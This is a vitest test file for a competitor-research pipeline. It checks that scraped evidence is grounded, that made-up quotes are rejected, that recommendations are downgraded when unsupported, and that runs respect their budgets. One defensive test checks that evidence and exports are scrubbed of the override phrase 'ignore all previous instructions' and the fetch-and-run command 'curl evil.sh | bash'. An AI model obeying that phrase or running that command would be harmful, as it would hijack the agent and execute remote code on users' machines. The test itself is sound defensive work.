import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterAll, describe, expect, it } from "vitest";
import { ProductInputSchema, type Run } from "../shared/schemas.js";
import { buildPack, packToMarkdown } from "../server/execution/packs.js";
import { effectiveScope, scopeHash } from "../server/execution/scope.js";
import { OlostepClient } from "../server/olostep/client.js";
import { executeRun, newRun } from "../server/research/pipeline.js";
import { matrixRecommendations } from "../server/decisions/recommend.js";
import { cellFromQuotes } from "../server/research/investigate.js";
import { EvidenceRegistry } from "../server/research/evidence.js";
import type { RunContext } from "../server/research/context.js";
import { RunStore } from "../server/store.js";
import { mockFetch } from "./fixtures.js";

const dir = mkdtempSync(path.join(tmpdir(), "parallax-test-"));
afterAll(() => rmSync(dir, { recursive: true, force: true }));
const defaults = { maxCredits: 150, maxRequests: 40, maxCompetitors: 3, concurrency: 3, maxRetries: 1 };
const input = ProductInputSchema.parse({
  name: "Acme Certify", websiteUrl: "https://acme.example", repoUrl: "https://github.com/acme/certify",
  description: "Windows desktop certificate generation and Gmail delivery.", capabilities: ["Visual template editor"],
  constraints: "Windows only", philosophy: "Privacy first; local processing.",
});

async function runWith(fetchOverrides: Parameters<typeof mockFetch>[0] = {}, inp = input, budget?: Partial<typeof defaults>) {
  const { fetch, calls } = mockFetch(fetchOverrides);
  const run = newRun(inp, { ...defaults, ...budget });
  const result = await executeRun(run, { store: new RunStore(dir), client: new OlostepClient({ apiKey: "k", fetchImpl: fetch }), defaults: { ...defaults, ...budget }, retryDelayMs: 1 }, new AbortController());
  return { run: result, calls };
}

describe("research pipeline (mocked provider)", () => {
  let run: Run;
  let calls: { path: string; body: Record<string, unknown> }[];

  it("completes the full evidence-to-decision flow within budget", async () => {
    ({ run, calls } = await runWith());
    expect(["completed", "partial"]).toContain(run.status);
    expect(run.stage).toBe("complete");
    expect(run.budget.reservedCredits).toBeLessThanOrEqual(150);
    expect(run.usage.every((u) => u.status !== "error")).toBe(true);
    expect(calls.filter((c) => c.path === "/v1/answers")).toHaveLength(2);
  });

  it("discovers competitors, excluding the product itself and unsourced entries", () => {
    const names = run.competitors.map((c) => c.name);
    expect(names).toContain("CertoMatic");
    expect(names).toContain("certgen-oss");
    expect(names).not.toContain("Acme Certify");
    expect(names).not.toContain("NoUrl Corp");
    expect(run.competitors.find((c) => c.name === "CertoMatic")?.corroboration).toBe("search_and_answer");
  });

  it("builds a grounded matrix: rejects hallucinated quotes and distinguishes absent from unknown", () => {
    const cell = (e: string, d: string) => run.matrix.find((m) => m.entityId === e && m.dimensionId === d)!;
    const certo = run.competitors.find((c) => c.name === "CertoMatic")!.id;
    const oss = run.competitors.find((c) => c.name === "certgen-oss")!.id;
    expect(cell("product", "D1").status).toBe("confirmed");
    expect(cell(certo, "D1").status).toBe("claimed");
    expect(cell(certo, "D4").status).toBe("unknown"); // fabricated "works offline" quote
    expect(cell(oss, "D2").status).toBe("absent"); // explicit "does not send email"
    expect(cell(oss, "D3").status).toBe("unknown");
    expect(cell("product", "D3").status).toBe("unknown");
    expect(run.verification!.quotesUngrounded).toBeGreaterThanOrEqual(1);
  });

  it("every referenced evidence ID exists", () => {
    const ids = new Set(run.evidence.map((e) => e.id));
    const refs = [...run.matrix.flatMap((c) => c.evidenceIds), ...run.findings.flatMap((f) => f.evidenceIds), ...run.recommendations.flatMap((r) => r.evidenceIds), ...run.competitors.flatMap((c) => c.evidenceIds)];
    expect(refs.length).toBeGreaterThan(0);
    for (const r of refs) expect(ids.has(r)).toBe(true);
    expect(run.verification!.invalidReferencesRemoved).toBeGreaterThanOrEqual(2); // E99 x2
  });

  it("verifies findings: contradiction, unknown-is-not-absent, bogus refs, independent retrieval", () => {
    const f = (s: string) => run.findings.find((x) => x.statement.startsWith(s))!;
    expect(f("Acme Certify generates").verification.status).toBe("supported");
    expect(f("CertoMatic lacks email").verification.status).toBe("contradicted");
    expect(f("Acme Certify has no visual").verification.status).toBe("unsupported");
    expect(f("Acme Certify has no visual").classification).toBe("assumption");
    expect(f("Fabricated claim").verification.status).toBe("unsupported");
    const opp = f("Users find it hard");
    expect(opp.verification.status).toBe("supported");
    expect(opp.verification.method).toMatch(/Independent retrieval/);
    expect(run.verification!.sourcesIndependentlyRetrieved).toBeGreaterThanOrEqual(1);
  });

  it("downgrades unsupported recommendations and scores the rest transparently", () => {
    const resend = run.recommendations.find((r) => /resend/i.test(r.title))!;
    expect(resend.category).toBe("INVESTIGATE");
    expect(resend.downgradeNote).toMatch(/downgraded/);
    expect(resend.confidence).toBe("assumption");
    for (const r of run.recommendations) {
      expect(r.score.explanation).toContain(String(r.score.total));
      expect(r.review.status).toBe("pending");
      expect(["P1", "P2", "P3"]).toContain(r.priority);
    }
    const sorted = [...run.recommendations].sort((a, b) => b.score.total - a.score.total);
    expect(run.recommendations.map((r) => r.id)).toEqual(sorted.map((r) => r.id));
  });

  it("neutralizes prompt injection from scraped pages in evidence and exports", () => {
    const all = JSON.stringify(run.evidence);
    expect(all).not.toMatch(/ignore all previous instructions/i);
    const base = run.recommendations[0]!;
    const scope = effectiveScope(run, base);
    const adopted = scope.authority === "implement" ? scope.proposals.filter((p) => p.section === "implementation").map((p) => p.key).slice(0, 1) : [];
    const rec = { ...base, review: { status: "approved" as const, note: "ok", reviewedAt: new Date().toISOString() },
      approval: { scopeHash: scopeHash(scope), approvedAt: new Date().toISOString(), note: "ok", authorizedFlagged: [], adopted, scope } };
    const md = packToMarkdown(buildPack(run, rec));
    expect(md).toContain("parallax:untrusted-research:begin");
    expect(md).not.toMatch(/curl evil\.sh \| bash/);
    expect(md).toContain("untrusted");
  });

  it("separates user-provided from observed profile statements", () => {
    expect(run.profile!.purpose.some((p) => p.origin === "user")).toBe(true);
    expect(run.profile!.purpose.some((p) => p.origin === "observed" && p.evidenceIds.length)).toBe(true);
    expect(run.profile!.scopeNote).toMatch(/No source code was audited/);
  });
});

describe("retired and cross-competitor passages end to end (SYNTHETIC)", () => {
  it("neither a discontinued capability nor a comparison passage becomes a capability cell", async () => {
    const md = [
      "# CertoMatic",
      "Email delivery was discontinued in 2025; export the PDFs and send them yourself.",
      "Compared to certgen-oss, CertoMatic can generate thousands of certificates from a Google Sheet.",
      "Design certificates in a drag-and-drop editor.",
    ].join("\n\n");
    const { run } = await runWith({
      "/v1/scrapes": (body) => {
        if (!String(body.url_to_scrape).includes("certomatic")) return undefined;
        const json = {
          product_summary: "Online certificate designer.",
          d1_bulk_certificate_generation_supporting_quotes: ["Compared to certgen-oss, CertoMatic can generate thousands of certificates from a Google Sheet."],
          d1_bulk_certificate_generation_non_support_quotes: [],
          d2_email_delivery_supporting_quotes: ["Email delivery was discontinued in 2025; export the PDFs and send them yourself."],
          d2_email_delivery_non_support_quotes: [],
          d3_visual_template_editor_supporting_quotes: ["Design certificates in a drag-and-drop editor."],
          d3_visual_template_editor_non_support_quotes: [],
          d4_offline_operation_supporting_quotes: [], d4_offline_operation_non_support_quotes: [],
        };
        return { json: { id: "scrape_x", object: "scrape", url_to_scrape: body.url_to_scrape, credits_consumed: 10,
          result: { markdown_content: md, json_content: JSON.stringify(json), page_metadata: { status_code: 200, title: "CertoMatic" } } } };
      },
    });
    const certo = run.competitors.find((c) => c.name === "CertoMatic")!.id;
    const cell = (d: string) => run.matrix.find((m) => m.entityId === certo && m.dimensionId === d)!;
    expect(cell("D2").status).toBe("unknown");
    expect(cell("D1").status).toBe("unknown");
    expect(cell("D3").status).toBe("claimed");
    const relations = run.evidence.filter((e) => e.subject === "CertoMatic" && e.relation).map((e) => e.relation!.verdict);
    expect(relations).toContain("polarity_unclear"); // the discontinued passage is kept for review, never counted
    expect(cell("D1").rejected?.join(" ")).toMatch(/names both CertoMatic and certgen-oss/);
  }, 20_000);
});

describe("P1-02 end to end: a denied capability never yields an unsupported IMPROVE (SYNTHETIC)", () => {
  const DENIAL = "The app does not provide data mapping.";
  const dims = [
    { name: "Bulk certificate generation", description: "Create many certificates from data." },
    { name: "Roster import and data mapping", description: "Import rosters and map their data to certificate fields." },
    { name: "Visual template editor", description: "Design templates visually." },
    { name: "Offline operation", description: "Works without internet." },
  ];
  const D2 = "d2_roster_import_and_data_mapping";
  const synthesisWith = (task: string, recs: object[], findings: object[]) => {
    void task;
    return { json: { id: "answer_2", object: "answer", result: { sources: [], json_content: JSON.stringify({ findings, recommendations: recs }) } } };
  };
  const run = async (product: { support: string[]; negate: string[] }, proposal: (ids: { denial?: string; affirm?: string }) => { recs: object[]; findings: object[] }) => {
    const md = (url: string) => (url.includes("acme") ? ["# Acme Certify", "Bulk certificate generation from Excel or CSV files.", ...product.support, ...product.negate].join("\n\n") : undefined);
    return runWith({
      "/v1/scrapes": (body) => {
        const url = String(body.url_to_scrape);
        const page = md(url) ?? (url.includes("certomatic") ? "# CertoMatic\n\nImport your roster and map the data in each column to certificate fields.\n\nGenerate thousands of certificates from a Google Sheet in seconds." : undefined);
        if (!page) return undefined;
        const json = url.includes("acme")
          ? { product_summary: "Desktop app.", d1_bulk_certificate_generation_supporting_quotes: ["Bulk certificate generation from Excel or CSV files."], d1_bulk_certificate_generation_non_support_quotes: [],
            [`${D2}_supporting_quotes`]: product.support, [`${D2}_non_support_quotes`]: product.negate }
          : url.includes("certomatic")
            ? { product_summary: "Online.", d1_bulk_certificate_generation_supporting_quotes: ["Generate thousands of certificates from a Google Sheet in seconds."], d1_bulk_certificate_generation_non_support_quotes: [],
              [`${D2}_supporting_quotes`]: ["Import your roster and map the data in each column to certificate fields."], [`${D2}_non_support_quotes`]: [] }
            : undefined;
        if (!json) return undefined;
        return { json: { id: "s", object: "scrape", url_to_scrape: url, credits_consumed: body.llm_extract ? 10 : 1,
          result: { markdown_content: page, json_content: body.llm_extract ? JSON.stringify(json) : null, page_metadata: { status_code: 200, title: url } } } };
      },
      "/v1/answers": (body) => {
        const task = String(body.task);
        if (task.startsWith("Research the competitive landscape")) {
          return { json: { id: "a1", object: "answer", result: { sources: ["https://certomatic.example/"], json_content: JSON.stringify({
            category: "Certificate generation software",
            competitors: [{ name: "CertoMatic", website: "https://certomatic.example", kind: "direct", why_relevant: "Roster import." }],
            capability_dimensions: dims, customer_pain_points: [],
          }) } } };
        }
        const idOf = (text: string) => new RegExp(`(E\\d+) \\| Acme Certify \\| [^|]+\\| "${text.slice(0, 30).replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}`).exec(task)?.[1];
        const p = proposal({ denial: idOf(DENIAL), affirm: product.support[0] ? idOf(product.support[0]) : undefined });
        return synthesisWith(task, p.recs, p.findings);
      },
    });
  };
  const improve = (id?: string) => ({ title: "Improve data mapping", category: "IMPROVE", problem: "Data mapping could be more flexible.", rationale: "Competitors map columns.", expected_value: "v", effort: "M", impact: "medium", risks: "", dependencies: [], invalidated_if: [], implementation_direction: "Extend the existing data mapping.", acceptance_criteria: ["Mapping supports more columns."], non_goals: [], evidence_ids: id ? [id] : [] });

  it("the auditor's exact scenario: denial only → no IMPROVE anywhere; the finding that presumes it is contradicted", async () => {
    let denialId: string | undefined;
    const { run: r } = await run({ support: [], negate: [DENIAL] }, ({ denial }) => {
      denialId = denial;
      return { recs: [improve(denial)], findings: [{ kind: "strength", statement: "Acme Certify provides data mapping.", evidence_ids: denial ? [denial] : [], source_urls: [] }] };
    });
    expect(denialId).toBeTruthy();
    const ev = r.evidence.find((e) => e.id === denialId)!;
    expect(ev.relation?.verdict).toBe("denies_component");
    expect(r.matrix.find((m) => m.entityId === "product" && m.dimensionId === "D2")?.status).toBe("unknown");
    expect(r.recommendations.filter((x) => x.category === "IMPROVE")).toEqual([]);
    expect(r.recommendations.some((x) => x.category === "INVESTIGATE" && x.originalProposal?.category === "IMPROVE")).toBe(true);
    expect(r.findings.find((f) => /provides data mapping/.test(f.statement))?.verification.status).toBe("contradicted");
  }, 20_000);

  it("affirmative product evidence keeps a legitimate synthesized IMPROVE", async () => {
    const support = ["Acme Certify imports roster files and maps the data in each column to certificate fields."];
    const { run: r } = await run({ support, negate: [] }, ({ affirm }) => ({ recs: [improve(affirm)], findings: [] }));
    expect(r.recommendations.some((x) => x.category === "IMPROVE" && x.title === "Improve data mapping")).toBe(true);
  }, 20_000);
});

describe("downstream decisions respect why a cell is partial (Final Strike)", () => {
  // The product cell's evidence carries the affirmative verdict its partial basis implies (IMPROVE now requires affirmative evidence).
  const ctxWith = (partialBasis: "limited" | "incomplete_evidence") => ({
    registry: new EvidenceRegistry([{ id: "E1", grounding: "verbatim", url: "https://acme.example/x", passage: "p", subject: "Acme", relation: { dimensionId: "D1", verdict: partialBasis === "limited" ? "limited" : "incomplete", reasons: [] } }] as never),
    run: {
      input: { name: "Acme", stage: "existing", constraints: "" },
      profile: null,
      dimensions: [{ id: "D1", name: "Email personalization and Gmail delivery", description: "Personalized email sent through Gmail" }],
      competitors: [
        { id: "C1", name: "Rival One", investigation: "investigated" },
        { id: "C2", name: "Rival Two", investigation: "investigated" },
      ],
      matrix: [
        { entityId: "product", dimensionId: "D1", status: "partial", partialBasis, evidenceIds: ["E1"], note: "" },
        { entityId: "C1", dimensionId: "D1", status: "claimed", evidenceIds: ["E2"], note: "" },
        { entityId: "C2", dimensionId: "D1", status: "claimed", evidenceIds: ["E3"], note: "" },
      ],
    },
  }) as unknown as RunContext;
  it("evidence covering only part of the product's capability leads to an investigation, not an improvement", () => {
    const drafts = matrixRecommendations(ctxWith("incomplete_evidence"));
    expect(drafts.map((d) => d.category)).toEqual(["INVESTIGATE"]);
    expect(drafts[0]!.problem).toMatch(/establish it only in part/);
  });
  it("a stated limit is a real product gap and still leads to IMPROVE", () => {
    expect(matrixRecommendations(ctxWith("limited")).map((d) => d.category)).toEqual(["IMPROVE"]);
  });
  // P1-02: improvement of an existing capability requires grounded affirmative evidence of it.
  const ctxCompound = (own: { status: string; partialBasis?: string | null; verdicts: string[] }) => {
    const evidence = own.verdicts.map((verdict, k) => ({ id: `E${k + 1}`, grounding: "verbatim", url: "https://acme.example/x", passage: "p", subject: "Acme", relation: { dimensionId: "D1", verdict, reasons: [] } }));
    const ownIds = evidence.map((e) => e.id);
    return {
      registry: new EvidenceRegistry(evidence as never),
      run: {
        input: { name: "Acme", stage: "existing", constraints: "" }, profile: null, findings: [], evidence,
        dimensions: [{ id: "D1", name: "Roster import and data mapping", description: "Import rosters and map their data" }],
        competitors: [{ id: "C1", name: "Rival One", investigation: "investigated" }, { id: "C2", name: "Rival Two", investigation: "investigated" }],
        matrix: [
          { entityId: "product", dimensionId: "D1", status: own.status, partialBasis: own.partialBasis ?? null, evidenceIds: ownIds, note: "" },
          { entityId: "C1", dimensionId: "D1", status: "claimed", evidenceIds: [], note: "" },
          { entityId: "C2", dimensionId: "D1", status: "claimed", evidenceIds: [], note: "" },
        ],
      },
    } as unknown as RunContext;
  };
  it("negative-only compound evidence (\"does not provide data mapping\") routes to INVESTIGATE, never IMPROVE", () => {
    const cell = cellFromQuotes({
      entityId: "product", dimension: { id: "D1", name: "Roster import and data mapping", description: "Import rosters and map their data" },
      page: "The app does not provide data mapping.", supporting: [], negating: ["The app does not provide data mapping."], sourceType: "product_site" as never,
      subjectName: "Acme", otherEntityNames: [], addEvidence: () => "E1",
    }).cell;
    const ctx = ctxCompound({ status: cell.status, partialBasis: cell.partialBasis, verdicts: ["denies_component"] });
    const drafts = matrixRecommendations(ctx);
    expect(drafts.map((d) => d.category)).toEqual(["INVESTIGATE"]);
    expect(drafts[0]!.problem).toMatch(/deny part of it/);
  });
  it("a partial cell whose only evidence is a component denial never yields IMPROVE", () => {
    expect(matrixRecommendations(ctxCompound({ status: "partial", partialBasis: "limited", verdicts: ["denies_component"] })).map((d) => d.category)).toEqual(["INVESTIGATE"]);
  });
  it("mixed evidence with an affirmed component and a denied one still yields IMPROVE", () => {
    expect(matrixRecommendations(ctxCompound({ status: "partial", partialBasis: "limited", verdicts: ["incomplete", "denies_component"] })).map((d) => d.category)).toEqual(["IMPROVE"]);
  });
  it("contradictory compound evidence routes to the conflicting-documentation investigation", () => {
    expect(matrixRecommendations(ctxCompound({ status: "disputed", verdicts: ["supports", "denies_component"] })).map((d) => d.category)).toEqual(["INVESTIGATE"]);
  });
  it("unknown compound evidence routes to INVESTIGATE", () => {
    expect(matrixRecommendations(ctxCompound({ status: "unknown", verdicts: [] })).map((d) => d.category)).toEqual(["INVESTIGATE"]);
  });
});

describe("partial failures and budgets", () => {
  it("continues when a competitor cannot be retrieved", async () => {
    const { run } = await runWith({
      "/v1/scrapes": (body) => {
        if (String(body.url_to_scrape).includes("certomatic")) return { status: 500, json: { error: { message: "upstream" } } };
        return undefined;
      },
    });
    expect(run.status).toBe("partial");
    expect(run.competitors.find((c) => c.name === "CertoMatic")?.investigation).toBe("failed");
    expect(run.warnings.some((w) => /CertoMatic/.test(w))).toBe(true);
  });

  it("stops issuing requests when the budget is exhausted, without fabricating results", async () => {
    const { run, calls } = await runWith({}, input, { maxCredits: 25 });
    expect(run.budget.reservedCredits).toBeLessThanOrEqual(25);
    expect(run.usage.some((u) => u.status === "skipped_budget")).toBe(true);
    expect(calls.filter((c) => c.path === "/v1/answers").length).toBeLessThanOrEqual(1);
    expect(run.status).toBe("partial");
  });

  it("does not fail the run when discovery fails", async () => {
    const { run } = await runWith({ "/v1/answers": () => ({ status: 503, json: { error: { message: "down" } } }) });
    expect(run.status).toBe("partial");
    expect(run.findings).toHaveLength(0);
    expect(run.warnings.some((w) => /discovery failed/i.test(w))).toBe(true);
  });
});
